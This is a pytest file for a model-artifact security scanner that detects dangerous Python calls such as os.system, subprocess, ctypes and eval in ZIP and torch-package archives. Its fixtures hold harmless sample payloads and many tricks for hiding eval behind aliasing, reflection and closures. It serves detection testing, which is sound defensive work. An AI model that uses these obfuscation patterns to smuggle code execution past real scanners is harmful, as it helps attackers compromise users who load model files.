def test_high_risk_python_calls_ignores_benign_operator_accessor_names(source: bytes) -> None:
    calls = high_risk_python_calls_in_source(source)

    assert not calls


def test_scan_zip_python_member_emits_separate_check_per_rule_code(tmp_path: Path) -> None:
    archive_path = tmp_path / "source_bundle.zip"
    member = "src/handler.py"
    source = (
        "import operator\n"
        "import os\n"
        "from ctypes import CDLL as load\n"
        "import subprocess as sp\n"
        "operator.attrgetter('system')(os)('id')\n"
        "os.popen('echo a')\n"
        "sp.run(['echo', 'b'], check=False)\n"
        "load('libpayload.so')\n"
    )

    result = _scan_python_zip_member(archive_path, source, member)

    checks = _failed_checks(result, "Python Archive Member Security")
    assert [(check.rule_code, check.severity, check.details["reason"]) for check in checks] == [
        ("S101", IssueSeverity.WARNING, "high-risk calls: os.popen, os.system"),
        ("S103", IssueSeverity.WARNING, "high-risk calls: subprocess.run"),
        ("S110", IssueSeverity.CRITICAL, "high-risk calls: ctypes.CDLL"),
    ]
    assert all(check.details["entry"] == member and check.location == f"{archive_path}:{member}" for check in checks)


def test_scan_zip_honors_max_mar_python_analysis_bytes_config(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    """Generic ZIP Python analysis stays focused on Python-source coverage."""
    monkeypatch.setattr("modelaudit.scanners.onnx_scanner._check_onnx", lambda: False)
    archive_path = tmp_path / "source_bundle.zip"
    # ~60 KB payload; a 1 KB configured cap must cause the scanner to mark this
    # member analysis incomplete instead of silently reading the whole thing.
    source = "import os\nos.system('echo hidden')\n" + ("# pad\n" * 10_000)
    with zipfile.ZipFile(archive_path, "w") as archive:
        archive.writestr("handler.py", source)

    result = ZipScanner({"max_mar_python_analysis_bytes": 1024}).scan(str(archive_path))

    python_checks = _failed_checks(result, "Python Archive Member Security")
    assert len(python_checks) == 1
    details = python_checks[0].details
    assert details["analysis_incomplete"] is True
    assert details["max_scan_bytes"] == 1024
    assert details["file_size"] >= 60_000
    reasons = result.metadata["scan_outcome_reasons"]
    assert "zip_python_member_analysis_incomplete" in reasons
    assert "onnx_tentative_candidate_analysis_unavailable" not in reasons


@pytest.mark.parametrize(
    ("decorator", "access", "unsafe"),
    [
        ("def property(fn): return fn", "b.child", False),
        ("def property(fn): return fn", "b.child()", True),
        ("def property(fn): return fn", "getattr(b, 'child')()", True),
        ("def property(fn): return fn", "fn=b.child; fn()", True),
        ("", "b.child", True),
    ],
)
def test_torch_package_method_writes_require_invocation(
    tmp_path: Path, decorator: str, access: str, unsafe: bool
) -> None:
    source = (
        f"callbacks=[len]\n{decorator}\nclass Box:\n    @property\n    def child(self): callbacks[0]=eval\n"
        f"b=Box()\n{access}\nanswer=callbacks[0]('1+1')"
    )
    _assert_package_findings(tmp_path, source, {"S104"} if unsafe else set())


def _write_torch_package(
    path: Path, *modules: str, marker_root: str = "bundle", extra: dict[str, str] | None = None
) -> None:
    # PackageExporter puts the version under .data and allows arbitrary pickle resource paths.
    with zipfile.ZipFile(path, "w") as archive:
        archive.writestr("bundle/weights/data.pkl", pickle.dumps({"size": 1}, protocol=2))
        for index, source in enumerate(modules):
            archive.writestr(f"bundle/lib/entry{index}.py", source)
        archive.writestr(f"{marker_root}/.data/extern_modules", "\n")
        archive.writestr("bundle/.data/python_version", "3.12.0")
        archive.writestr("bundle/.data/version", "6\n")
        archive.writestr("bundle/byteorder", "little")
        for name, text in (extra or {}).items():
            archive.writestr(name, text)


def _scan_package(
    path: Path, *modules: str, reason: str | None = None, extra: dict[str, str] | None = None
) -> ScanResult:
    _write_torch_package(path, *modules, extra=extra)
    result = ZipScanner().scan(str(path))
    if reason is not None:
        assert not result.success
        assert any(reason in check.details.get("reasons", []) for check in result.checks)
    return result


@pytest.mark.parametrize(
    ("source", "expected"),
    [
        ("class C(str): x=property(eval)\nanswer=C('1+1').x", {"S104"}),
        ("class C(str): x=property(eval)\nc=C('1+1'); answer=getattr(c,'x')", {"S104"}),
        ("class C(str): x=property(len)\nanswer=C('1+1').x", set()),
        ("class C:pass\nc=C(); c.x=property(eval); answer=c.x", set()),
        ("cb=eval\nclass C(str):x=property(cb,(cb:=len))\nanswer=C('1+1').x", {"S104"}),
        ("class C(str): x=property(eval)\nanswer=C.x; c=C('1+1')", set()),
        ("if False:\n    class Box:\n        def run(self): return eval('1+1')", set()),
        ("if True:\n    class Box:\n        def run(self): return eval('1+1')", {"S104"}),
        (
            "eval = len\nclass C:\n @staticmethod\n def go(): return eval('1+1')\ndel eval; getattr(C(), 'go')()",
            {"S104"},
        ),
        (
            "builtins = len\nclass C:\n def go(self): return builtins.eval('1+1')\nimport builtins; [C()][0].go()",
            {"S104"},
        ),
        ("eval = len\nclass Box:\n    def run(self): return eval('x')", set()),
        ("if True:\n    eval = len\n    class Box:\n        def run(self): return eval('x')", set()),
        ("if True:\n    len = eval\n    class Box:\n        def run(self): return len('1+1')", {"S104"}),
        (
            "q=[len]\nclass Box:\n    def child(self): q[0]=eval\n"
            "    def trigger(self, x=[locals][0]()['child'](None)): pass\nanswer=q[0]('3*2')",
            {"S104"},
        ),
        (
            "q=[len]\nclass Box:\n    def child(self): q[0]=eval\n"
            "    def run(self,src): self.child(); return q[0](src)\nb=Box(); b.child; answer=q[0]('3*2')",
            {"S104"},
        ),
        (
            "q=[len]\ndef __p(fn): return fn\n_Box__p=property\nclass Box:\n"
            "    @__p\n    def child(self): q[0]=eval\nb=Box(); b.child; answer=q[0]('3*2')",
            {"S104"},
        ),
        ("from __future__ import annotations\ndef transform(x: eval('T')): return x", set()),
        ("list = lambda x: [len]\nclass Box:\n    def run(self): return list([eval])[0]('x')", set()),
        ("from builtins import list\nclass Box:\n    def run(self): return list([eval])[0]('1+1')", {"S104"}),
        ("from .operator import call; answer = call(eval, 'x')", set()),
        ("from operator import call; answer = call(eval, '1+1')", {"S104"}),
        ("class Box:\n    def run(self):\n        from .functools import partial\n        partial(eval, 'x')()", set()),
        (
            "getattr = lambda obj, key: len\nclass Box:\n    def run(self): return getattr(__builtins__, 'eval')('x')",
            set(),
        ),
        (
            "def build():\n    eval = len\n    class Box:\n        def run(self): return eval('x')\n    return Box()",
            set(),
        ),
        ("def eval(x): return x\nclass Box:\n    def run(self): return eval('x')", set()),
        ("from builtins import len as eval\nclass Box:\n    def run(self): return [[eval]][0][0]('x')", set()),
        ("len = eval\nclass Box:\n    def run(self): return [[len]][0][0]('1+1')", {"S104"}),
        ("import builtins\nclass Box:\n    def run(self): return [[builtins.eval]][0][0]('1+1')", {"S104"}),
        ("slots = [[eval]]; row = slots[0]; answer = row[0]('1+1')", {"S104"}),
        ("slots = [[eval]]; row = slots.__getitem__(0); answer = row[0]('1+1')", {"S104"}),
        ("slots = [[len]]; row = slots.__getitem__(0); answer = row[0]('1+1')", set()),
        ("slots = [[len], [eval]]; row = slots[0]; answer = row[0]('1+1')", set()),
        ("slots = [[__import__]]; row = slots[0]; row[0]('os'); import os; os.system('echo')", {"S106", "S101"}),
    ],
)
def test_torch_package_python_aliases(tmp_path: Path, source: str, expected: set[str]) -> None:
    _assert_package_findings(tmp_path, source, expected)


def _assert_package_findings(tmp_path: Path, source: str, expected: set[str]) -> set[str]:
    path = tmp_path / "renamed.pt"
    _write_torch_package(path, source)
    result = core.scan_model_directory_or_file(str(path), cache_enabled=False)

    findings = [issue for issue in result.issues if issue.severity in {IssueSeverity.WARNING, IssueSeverity.CRITICAL}]
    assert {issue.rule_code for issue in findings} == expected
    assert all(issue.location == f"{path}:bundle/lib/entry0.py" for issue in findings)
    assert core.determine_exit_code(result) == (1 if expected else 0)
    return {reason for check in result.checks for reason in check.details.get("reasons", [])}


def _torch_box(callback: str, default: str = "") -> str:
    return (
        f"class Box:\n{default}    def __init__(self): self.callback = {callback}\n"
        "    def run(self): return self.callback('1+1')\n"
    )


def _package_calls(source: str, *, peers: bool = False) -> tuple[set[HighRiskPythonCall], set[str]]:
    limits: set[str] = set()
    calls = high_risk_python_calls_in_source(source.encode(), builtin_limits=limits, package_has_peers=peers)
    return calls, limits


def _assert_unresolved_method(source: str, *, peers: bool = False) -> None:
    _, limits = _package_calls(source, peers=peers)
    assert limits == {"jit_unresolved_method"}


def _assert_package_eval_risk(source: str) -> None:
    calls, limits = _package_calls(source)
    assert any(call.name == "eval" for call in calls) or "jit_unresolved_method" in limits


def _assert_package_calls(source: str, expected: set[str], *, peers: bool = False) -> None:
    calls, limits = _package_calls(source, peers=peers)
    assert {(call.name, call.rule_code) for call in calls} == {(name, "S104") for name in expected}
    assert not limits


@pytest.mark.parametrize(
    "select", ["f=Box().change", "f=getattr(Box(), 'change')", "b=Box(); f=b.change", "b=Box(); f=getattr(b, 'change')"]
)
def test_torch_package_saved_method_rebinds_global_at_invocation(select: str) -> None:
    source = "cb=eval\nclass Box:\n def change(self):\n  global cb\n  cb=len\n" + select + "\n"
    _assert_package_calls(source + "alias=f; alias(); cb('1+1')", set())
    _assert_package_calls(source + "old=cb; f(); old('1+1')", {"eval"})
    _assert_package_calls(source + "cb('1+1'); f()", {"eval"})
    _assert_package_calls(source + "if False: f()\ncb('1+1')", {"eval"})
    unsafe = source.replace("cb=eval", "cb=len", 1).replace("  cb=len", "  cb=eval")
    _assert_package_calls(unsafe + "f(); cb('1+1')", {"eval"})


@pytest.mark.parametrize(
    ("before", "after", "dangerous"),
    [
        ("eval = len", "Box().run()", False),
        ("", "Box().run(); eval = len", True),
        ("eval = len", "del eval; Box().run()", True),
        ("if globals().get('flag', False): eval = len", "Box().run()", True),
        ("eval = len", "from builtins import eval; Box().run()", True),
    ],
)
def test_torch_package_cross_method_call_in_module_context(
    tmp_path: Path, before: str, after: str, dangerous: bool
) -> None:
    _assert_package_findings(tmp_path, f"{before}\n{_torch_box('eval')}{after}", {"S104"} if dangerous else set())


@pytest.mark.parametrize(
    ("callback", "invocations", "expected"),
    [
        ("eval", "build(len).run()", set()),
        ("eval", "build(exec).run(); build(len).run()", {"exec"}),
        ("exec", "build(len).run()", {"exec"}),
    ],
)
def test_torch_package_factory_preserves_independent_cross_method_calls(
    callback: str, invocations: str, expected: set[str]
) -> None:
    source = f"def build(eval):\n{indent(_torch_box(callback), '    ')}    return Box()\n{invocations}"
    _assert_package_calls(source, expected)


@pytest.mark.parametrize(
    ("binding", "lookup", "expected"),
    [
        ("__builtins__ = {'eval': len}", "__builtins__['eval']", set()),
        ("__builtins__ = {'eval': eval}", "__builtins__['eval']", {"eval"}),
        ("vars = lambda obj: {'eval': len}", "vars(builtins)['eval']", set()),
        ("globals = lambda: {'__builtins__': {'eval': len}}", "globals()['__builtins__']['eval']", set()),
        ("locals = lambda: {'__builtins__': {'eval': len}}", "locals()['__builtins__']['eval']", set()),
        ("from builtins import getattr", "getattr(builtins, 'eval')", {"eval"}),
        ("from builtins import getattr as vars", "vars(builtins, 'eval')", {"eval"}),
    ],
)
def test_torch_package_method_keeps_lookup_helper_binding(binding: str, lookup: str, expected: set[str]) -> None:
    body = f"{binding}\n{_torch_box(lookup)}Box().run()"
    for program in (body, f"def factory():\n{indent(body, '    ')}\nfactory()"):
        _assert_package_calls(f"import builtins\n{program}", expected)


@pytest.mark.parametrize(
    ("statement", "postponed_risk"),
    [
        ("class Box:\n    def run(self) -> eval('T'): pass", False),
        ("value: [[eval]][0][0]('T') = 1", False),
        ("class Box:\n    value: eval('T') = 1", False),
        ("def run(value: int = eval('1+1')): pass", True),
        ("value: int = eval('1+1')", True),
        ("callback = eval; callback: object; callback('1+1')", True),
    ],
)
def test_torch_package_postpones_only_annotations(statement: str, postponed_risk: bool) -> None:
    _assert_package_calls(statement, {"eval"})
    _assert_package_calls("from __future__ import annotations\n" + statement, {"eval"} if postponed_risk else set())


@pytest.mark.parametrize("after", ["", "del eval"])
@pytest.mark.parametrize("declaration", ["global eval", "pass"])
def test_torch_package_factory_globals_remain_live(declaration: str, after: str) -> None:
    build = (
        f"eval = len\ndef build(text):\n {declaration}\n eval = len\n class Box:\n"
        "  def run(self): return eval(text)\n return Box()\n"
    )
    tail = f"\n{after}\nbox.run()"
    expected = {"eval"} if after and declaration == "global eval" else set()
    _assert_package_calls(build + "box = build('1+1')" + tail, expected)
    nested = "eval = len\ndef outer():\n" + indent(build + "return build('1+1')", " ")
    _assert_package_calls(nested + "\nbox = outer()" + tail, expected)


@pytest.mark.parametrize(
    "before,method,after,unsafe",
    [
        ("", "def run(self):global eval;return eval('1+1')", "", True),
        ("eval=len", "def run(self):global eval;return eval('1+1')", "del eval", True),
        ("eval=len", "def run(self):global eval;return eval('1+1')", "", False),
        (
            "eval=len",
            "def run(self):\n   def inner():global eval;return eval('1+1')\n   return inner()",
            "del eval",
            True,
        ),
        ("eval=len", "def run(self):\n   def inner():pass;return eval('1+1')\n   return inner()", "del eval", False),
        ("eval=len", "def read(self):global eval;return eval\n  def run(self):return eval('1+1')", "del eval", False),
    ],
)
def test_torch_package_factory_method_scope(before: str, method: str, after: str, unsafe: bool) -> None:
    source = (
        f"{before}\ndef build():\n eval=len\n class C:\n  {method}\n return C()\nc=build()\n{after}\nanswer=c.run()"
    )
    _assert_package_calls(source, {"eval"} if unsafe else set())


@pytest.mark.parametrize(
    ("during", "unsafe"),
    [
        ("getattr(Box(), 'run')()", True),
        ("box=Box(); fn=getattr(box, 'run'); fn()", True),
        ("getattr(Box(), 'run')", False),
        ("fn=getattr(Box(), 'run'); eval=len; fn()", False),
        ("getattr=lambda obj, key: lambda: 3; getattr(Box(), 'run')()", False),
    ],
)
def test_torch_package_reflected_method_reads_globals_at_invocation(during: str, unsafe: bool) -> None:
    source = f"eval=len\nclass Box:\n def run(self): return eval('1+1')\ndel eval\n{during}\neval=len"
    _assert_package_calls(source, {"eval"} if unsafe else set())


@pytest.mark.parametrize(
    ("during", "unknown"),
    [
        ("sorted([C()], key=C.run)", True),
        ("import builtins; builtins.min([C()], key=C.run)", True),
        ("fn=vars(C)['run']; fn((fn:=len))", False),
        ("vars(C)['run'](C())", False),
        ("methods=vars(C); methods['run'](None)", False),
        ("fn=C.__dict__['run']; fn(None)", False),
        ("c=C(); fn=C.__dict__['run']; fn(c)", False),
    ],
)
def test_torch_package_method_reads_temporary_global(tmp_path: Path, during: str, unknown: bool) -> None:
    source = f"eval=len\nclass C:\n def run(self): return eval('1+1')\ndel eval\n{during}\neval=len"
    assert _assert_package_findings(tmp_path, source, {"S104"}) == ({"jit_unresolved_method"} if unknown else set())
    assert not _assert_package_findings(tmp_path, source.replace("del eval", "eval=len"), set())


@pytest.mark.parametrize(
    ("during", "uncertain"),
    [
        ("[C()].sort(key=C.run)", True),
        ("items=[C()]; list(map(C.run, items))", True),
        ("sorted([], key=C.run)", False),
        ("sorted(['x'], key=len)", False),
        ("map(C.run, [C()])", False),
        ("def make(): return C()\nmake().run()", True),
        ("def make(): return C()\neval=len; make().run()", False),
        # Replacing a class member invalidates the instance's copied method.
        # A saved bound method may still invoke the original implementation.
        ("c=C(); C.run=lambda self: 3; getattr(c, 'run')()", True),
        ("c=C(); saved=c.run; C.run=lambda self: 3; c.run=saved; getattr(c, 'run')()", True),
        ("fn=vars(C)['run']; eval=len; fn(C())", False),
        ("vars(C); [len][0]('x')", False),
    ],
)
def test_torch_package_unresolved_call_during_temporary_global(tmp_path: Path, during: str, uncertain: bool) -> None:
    source = f"eval=len\nclass C:\n def run(self): return eval('1+1')\ndel eval\n{during}\neval=len"
    path = tmp_path / "bundle.pt"
    _write_torch_package(path, source)
    result = core.scan_model_directory_or_file(str(path), cache_enabled=False)
    assert not any(issue.rule_code == "S104" for issue in result.issues)
    assert core.determine_exit_code(result) == (2 if uncertain else 0)
    assert any("jit_unresolved_method" in check.details.get("reasons", []) for check in result.checks) is uncertain


@pytest.mark.parametrize(("method", "operation"), [("__str__", "str(instance)"), ("__neg__", "-instance")])
def test_torch_package_implicit_method_reads_temporary_global(method: str, operation: str) -> None:
    source = (
        f"eval=len\nclass C:\n def {method}(self):return str(eval('1+1'))\n"
        f"instance=C()\ndel eval\nanswer={operation}\neval=len"
    )
    _assert_unresolved_method(source)
    _assert_package_calls(source.replace("del eval", "eval=len"), set())


_RESOLVER_READER = (
    "import builtins\ngetattr=lambda obj,key:len\nclass C:\n def run(self):return getattr(builtins,'eval')('1+1')\n"
)


@pytest.mark.parametrize("expose", ["from builtins import getattr", "del getattr"])
def test_torch_package_temporary_resolver_can_expose_a_builtin(expose: str) -> None:
    source = (
        _RESOLVER_READER + f"{expose}\nvars(C)['run'](C())\nfrom builtins import getattr\ngetattr=lambda obj,key:len"
    )
    _assert_package_calls(source, {"eval"})
    _assert_package_calls(source.replace("vars(C)['run'](C())", "vars(C)['run']"), set())
    _assert_package_calls(source.replace("'eval'", "'len'").rsplit("\n", 1)[0], set())


def test_torch_package_conditional_resolver_survives_branch_merge() -> None:
    source = (
        _RESOLVER_READER
        + "if globals().get('flag', True): from builtins import getattr\nelse: getattr=lambda obj,key:len\n"
        "vars(C)['run'](C())\ngetattr=lambda obj,key:len"
    )
    _assert_package_calls(source, {"eval"})


@pytest.mark.parametrize("call", ["getattr(C(), 'run')()", "C().run()"])
@pytest.mark.parametrize(
    ("binding", "before", "unsafe"),
    [
        ("eval=len", "del eval", True),
        ("eval=builtins.eval", "", False),
        ("global eval; eval=builtins.eval", "", True),
        ("global eval; eval=len", "del eval", False),
    ],
)
def test_torch_package_method_skips_caller_locals(call: str, binding: str, before: str, unsafe: bool) -> None:
    source = (
        "import builtins\neval=len\nclass C:\n def run(self): return eval('1+1')\n"
        f"def f():\n {binding}\n return {call}\n{before}\nf()\neval=len"
    )
    _assert_package_calls(source, {"eval"} if unsafe else set())


@pytest.mark.parametrize("inner", ["def inner(): return cb('1+1')", "inner = (lambda: lambda: cb('1+1'))()"])
def test_torch_package_method_callback_keeps_its_own_closure(inner: str) -> None:
    source = (
        "cb=len\nclass C:\n def run(self,fn): return fn()\n"
        f"def f():\n cb=len\n {inner}\n cb=eval\n return C().run(inner)\nf()"
    )
    _assert_package_calls(source, {"eval"})


_GETTER = "getattr=lambda x,y:len"


@pytest.mark.parametrize(
    "binding,writer,change,control,lookup",
    [
        ("eval=len", "nonlocal eval;WRITE", "from builtins import eval", "eval=len", "eval"),
        ("cb=[len]", "nonlocal cb;cb=[WRITE]", "eval", "len", "cb[0]"),
        ("__builtins__={'eval':len};alias=__builtins__", "alias['eval']=WRITE", "eval", "len", "__builtins__['eval']"),
        ("list=lambda x:[len]", "nonlocal list;WRITE", "from builtins import list", "pass", "list([eval])[0]"),
        ("tuple=lambda x:[len]", "nonlocal tuple;WRITE", "from builtins import tuple", "pass", "tuple([eval])[0]"),
        (_GETTER, "nonlocal getattr;WRITE", "from builtins import getattr", _GETTER, "getattr(builtins,'eval')"),
        (_GETTER, "nonlocal getattr;WRITE", "from operator import getitem as getattr", _GETTER, "getattr([eval],0)"),
    ],
)
def test_torch_package_mutated_closure(binding: str, writer: str, change: str, control: str, lookup: str) -> None:
    source = (
        f"import builtins\ndef make():\n {binding}\n class C:\n  def enable(self):{writer}\n"
        f"  def run(self):return {lookup}('1+1')\n return C()\nobj=make()\nobj.enable()\nanswer=obj.run()"
    )
    _assert_unresolved_method(source.replace("WRITE", change))
    _assert_package_calls(source.replace("WRITE", control), set())


@pytest.mark.parametrize("callback", ["len", "eval"])
@pytest.mark.parametrize("result_expr", ["q[0]", "q[0] if True else len", "len if False else q[0]"])
def test_torch_package_indexed_property_reference_requires_call_evidence(
    tmp_path: Path, callback: str, result_expr: str
) -> None:
    setup = f"q=[eval]\nclass Box:\n @property\n def child(self):return {result_expr}\n"
    change = f"class Other:\n def __getitem__(self,key):return {callback}\nq=Other()\n"
    call = "answer=Box().child('1+1')\n"
    source = setup + change + call
    path = tmp_path / "bundle.pt"
    _write_torch_package(path, source)
    result = core.scan_model_directory_or_file(str(path), cache_enabled=False)
    finding = any(issue.rule_code == "S104" for issue in result.issues)
    assert not finding or callback == "eval"
    assert core.determine_exit_code(result) == (1 if finding else 2)
    if not finding:
        assert any("jit_unresolved_property" in check.details.get("reasons", []) for check in result.checks)
    for code, peers in ((setup + call + change + call, False), (source, True)):
        calls, _ = _package_calls(code, peers=peers)
        assert {c.name for c in calls} == {"eval"}
    assert {c.name for c in high_risk_python_calls_in_source(source.encode())} == {"eval"}


@pytest.mark.parametrize("write", ["__defaults__=([len],)", "__setattr__('__defaults__', ([len],))"])
def test_torch_package_property_uses_default_installed_before_first_read(write: str) -> None:
    setup = "q=[eval]\nclass Box:\n @property\n def child(self, callbacks=q):return callbacks[0]\n"
    replace = f"q[0]=len\nBox.child.fget.{write}\n"
    call = "answer=Box().child('1+1')\n"
    _assert_package_calls(setup + replace + call, set())
    _assert_package_calls(setup + replace.replace("[len]", "[eval]") + call, {"eval"})
    _assert_package_calls(setup + call + replace + call, {"eval"})
    _assert_package_calls(setup + "saved=Box().child\n" + replace + "saved('1+1')\n" + call, {"eval"})
    _assert_package_calls(setup + replace + call, {"eval"}, peers=True)


@pytest.mark.parametrize("mutation", ["from builtins import eval", "from builtins import eval; obj.run(); eval=len"])
def test_torch_package_factory_helper_can_change_a_shared_cell(mutation: str) -> None:
    source = (
        "def make():\n eval=len\n class C:\n  def run(self):return eval('1+1')\n"
        " obj=C()\n def enable():\n  nonlocal eval\n  MUTATE\n return obj,enable\n"
        "obj,enable=make()\nenable()\nanswer=obj.run()"
    )
    _assert_package_eval_risk(source.replace("MUTATE", mutation))
    _assert_package_calls(source.replace("MUTATE", "eval=len"), set())


def test_torch_package_method_callback_reads_pending_global_write() -> None:
    source = (
        "cb=len\nclass C:\n def run(self,fn):\n  global cb; cb=eval; ret=fn(); cb=len; return ret\n"
        "def f():\n def inner(): return cb('1')\n return C().run(inner)\nf()"
    )
    _assert_package_calls(source, {"eval"})


def test_torch_package_method_reads_globally_rebound_object() -> None:
    source = (
        "class A:\n def fn(self): return len\nclass B:\n def fn(self): return eval\ncb=A()\n"
        "class C:\n def run(self): return cb.fn()('1')\n"
        "def f():\n global cb; cb=B(); C().run(); cb=A()\nf()"
    )
    _assert_package_calls(source, {"eval"})


@pytest.mark.parametrize(
    "definition, call",
    [
        ("def run(self, cb=[eval][0]): return cb('1+1')", "getattr(C(), 'run')(eval)"),
        ("def run(self, cb=[eval][0]): return cb('1+1')", "getattr(C, 'run')(C(), eval)"),
        ("def run(self, cb=[eval][0]): return cb('1+1')", "vars(C)['run'](C(), eval)"),
        ("def run(self, cb=[eval][0]): return cb('1+1')", "C.__dict__['run'](C(), eval)"),
        ("def run(self, cb=len): return cb('1+1')", "ns=vars(C); saved=ns['run']; saved(C(), cb=eval)"),
        ("def run(self, cb=len): return cb('1+1')", "vars(C)['run'].__call__(C(), eval)"),
        ("def run(self, cb=len): return cb('1+1')", "saved=getattr(C, 'run'); saved(C(), cb=eval)"),
        ("@classmethod\n def run(cls, cb=len): return cb('1+1')", "getattr(C, 'run')(eval)"),
        ("@staticmethod\n def run(cb=len): return cb('1+1')", "getattr(C, 'run')(eval)"),
        ("def run(self, cb=len): return cb('1+1')", "saved=getattr(C(), 'run'); saved(cb=eval)"),
        (
            "def make(self):\n  class Inner:\n   cb=eval\n   def run(self): return self.cb('1+1')\n  return Inner()",
            "obj=getattr(C(), 'make')(); obj.run()",
        ),
        (
            "def make(self):\n  class Inner:\n   cb=eval\n   def run(self): return self.cb('1+1')\n  return Inner()",
            "obj=vars(C)['make'](C()); obj.run()",
        ),
    ],
)
def test_torch_package_reflection_rechecks_live_arguments_and_nested_classes(definition: str, call: str) -> None:
    setup = f"eval=len\nclass C:\n {definition}\n"
    _assert_package_calls(setup + call, set())
    _assert_package_calls(setup + "del eval\n" + call, {"eval"})


@pytest.mark.parametrize("invoke", ["getattr(C(),'run')(CB)", "getattr(C(),'run')(cb=CB)", "getattr(C,'run')(C(),CB)"])
def test_torch_package_reflected_coroutine_keeps_explicit_callback(invoke: str) -> None:
    prefix = "eval=len\nclass C:\n async def run(self,cb=[eval][0]):return cb('1+1')\ndel eval\n"
    source = prefix + "async def main():return await " + invoke
    _assert_package_calls(source.replace("CB", "eval"), {"eval"})
    _assert_package_calls(source.replace("CB", "len"), set())
    _assert_package_calls(prefix + invoke.replace("CB", "eval"), set())
    _assert_package_calls(prefix + invoke.replace("CB", "eval('1')"), {"eval"})


def test_torch_package_reflected_write_cannot_discard_a_risky_argument() -> None:
    source = "q=[len]\nclass C:\n def change(self,cb=len):q[0]=cb\ngetattr(C(),'change')({})\nq[0]('1+1')"
    _assert_package_calls(source.format("len"), set())
    calls, limits = _package_calls(source.format("eval"))
    assert any(call.name == "eval" for call in calls) or "jit_unresolved_property" in limits


@pytest.mark.parametrize("ending", ["", "; raise"])
def test_torch_package_exception_group_handlers_share_effects(ending: str) -> None:
    source = (
        "{0}=len\nclass C:\n def run(self): return {0}('1+1')\n"
        "try: raise ExceptionGroup('g', [TypeError(), ValueError()])\n"
        f"except* TypeError{{1}}{ending}\nexcept* ValueError: C().run()\n{{0}}=len"
    )
    _assert_package_calls(source.format("cb", ": cb=eval"), {"eval"})
    _assert_package_calls(source.format("cb", ": cb=len"), set())
    _assert_package_calls(source.format("eval", " as eval: pass"), {"eval"})
    _assert_package_calls(source.format("eval", " as exc: pass"), set())


def _during_callback_swap(method: str, *, name: str = "callback", prefix: str = "") -> str:
    return (
        f"{name}=len\n{prefix}class C:\n {method}\n"
        f"from builtins import eval as {name}\nanswer=[C()][0].run()\n{name}=len"
    )


@pytest.mark.parametrize(
    "binding", ["(self):callback=len;", "(self,callback=len):", "(self):from builtins import len as callback;"]
)
def test_torch_package_local_callback_ignores_temporary_global(binding: str) -> None:
    source = _during_callback_swap(f"def run{binding}return callback('1+1')")
    _assert_package_calls(source, set())
    unsafe = source.replace(binding, binding.replace("len", "eval"))
    calls, _ = _package_calls(unsafe)
    assert any(call.name == "eval" and call.rule_code == "S104" for call in calls)


@pytest.mark.parametrize(
    "helper",
    [
        "def nested():callback=len;return callback('1+1')",
        "def nested(callback=len):return callback('1+1')",
        "nested=lambda callback=len:callback('1+1')",
    ],
)
def test_torch_package_nested_helper_local_does_not_read_module_callback(helper: str) -> None:
    source = _during_callback_swap(f"def run(self):\n  {helper}\n  return nested()")
    _assert_package_calls(source, set())
    _assert_package_eval_risk(source.replace(helper, "def nested(callback=callback):return callback('1+1')"))


@pytest.mark.parametrize(
    "lookup",
    [
        "globals()['callback']",
        "globals().get('callback')",
        "(g:=globals)()['callback']",
        "(lambda:None).__globals__['callback']",
        "g['callback']",
    ],
)
def test_torch_package_nested_reflection_bypasses_shadowing(lookup: str) -> None:
    _assert_package_eval_risk(
        _during_callback_swap(
            "def run(self):\n  def nested():\n   callback=len\n"
            f"   return callback('') or {lookup}('1+1')\n  return nested()",
            prefix="g=globals()\n",
        )
    )


@pytest.mark.parametrize(
    "result",
    [
        "[cb('1') for cb in INPUT]",
        "{cb('1') for cb in INPUT}",
        "{0:cb('1') for cb in INPUT}",
        "list(cb('1') for cb in INPUT)",
    ],
)
def test_torch_package_comprehension_keeps_the_outer_iterable(result: str) -> None:
    source = _during_callback_swap(f"def run(self):return {result}", name="cb")
    _assert_package_calls(source.replace("INPUT", "[len]"), set())
    _assert_package_eval_risk(source.replace("INPUT", "[cb]"))


def test_torch_package_nested_global_bypasses_method_local() -> None:
    source = _during_callback_swap(
        "def run(self):\n  callback=len\n  def nested(): global callback; return callback('1+1')\n  return nested()"
    )
    _assert_package_eval_risk(source)
    _assert_package_calls(source.replace("global callback; ", ""), set())


def test_torch_package_inert_invoker_replacement_does_not_consume_key() -> None:
    # Static only. Never modify the process's real builtins.
    setup = "import builtins as b\nsaved=b.sorted\n"
    store = "b.sorted=lambda *args, **kwargs: []\n"
    call = "answer=b.sorted(['1+1', '10'], key=eval)"
    _assert_package_calls(setup + store + call, set())
    _assert_package_calls(setup + store + "b.sorted=saved\n" + call, {"eval"})
    _assert_package_calls(setup + "if flag: " + store + call, {"eval"})
    _assert_package_calls(setup + store + call.replace("'10'", "eval('10')"), {"eval"})


def test_torch_package_stale_reflected_method_cannot_overwrite_a_live_callback() -> None:
    source = (
        "q=[eval]\nclass C:\n def run(self): q[0]=len\n"
        "class Other:\n def run(self): pass\n"
        "c=C(); c.__class__=Other; getattr(c,'run')(); q[0]('1+1')"
    )
    _assert_package_calls(source, {"eval"})


def test_torch_package_factory_can_rebind_a_captured_builtin() -> None:
    _assert_package_calls(
        "eval = len\ndef build(text):\n class Box:\n  def run(self): return eval(text)\n"
        " return Box()\nbox = build('1+1'); del eval; box.run()",
        {"eval"},
    )
    body = f"eval = len\n{_torch_box('eval')}eval = builtins.eval\nreturn Box()"
    _assert_package_calls(f"import builtins\ndef build():\n{indent(body, '    ')}\nbuild().run()", {"eval"})
    _assert_package_calls(
        f"eval=len\nclass Outer:\n{indent(_torch_box('eval'), '    ')}del eval; Outer.Box().run()", {"eval"}
    )


@pytest.mark.parametrize("definition", ["class Box:", "def factory():"])
def test_torch_package_bounds_nested_definition_replay(definition: str) -> None:
    nested = "".join(" " * level + definition + "\n" for level in range(99))
    source = "eval('1+1')\n" + nested + " " * 99 + "pass"
    calls, limits = _package_calls(source)
    assert {call.name for call in calls} == {"eval"}
    assert limits == {"torch_package_ast_limit"}


@pytest.mark.parametrize(
    ("call", "unsafe"),
    [
        ("sorted([], key=eval)", False),
        ("list(map(eval, []))", False),
        ("map(eval, ['0'])", False),
        ("filter(eval, ['0'])", False),
        ("map(eval('len'), ['0'])", True),
        ("filter(eval, ['0']); next(answer)", True),
        ("map(eval, ['0']); list(globals()['answer'])", True),
        ("map(eval, ['0']); __all__ = ['answer']", True),
        ("list(filter(eval, ()))", False),
        ("min({}, key=eval, default=None)", False),
        ("sorted([], key=eval('len'))", True),
        ("sorted(['0'], key=eval)", True),
        ("list(map(eval, ['0']))", True),
        ("list(map(eval, items))", True),
    ],
)
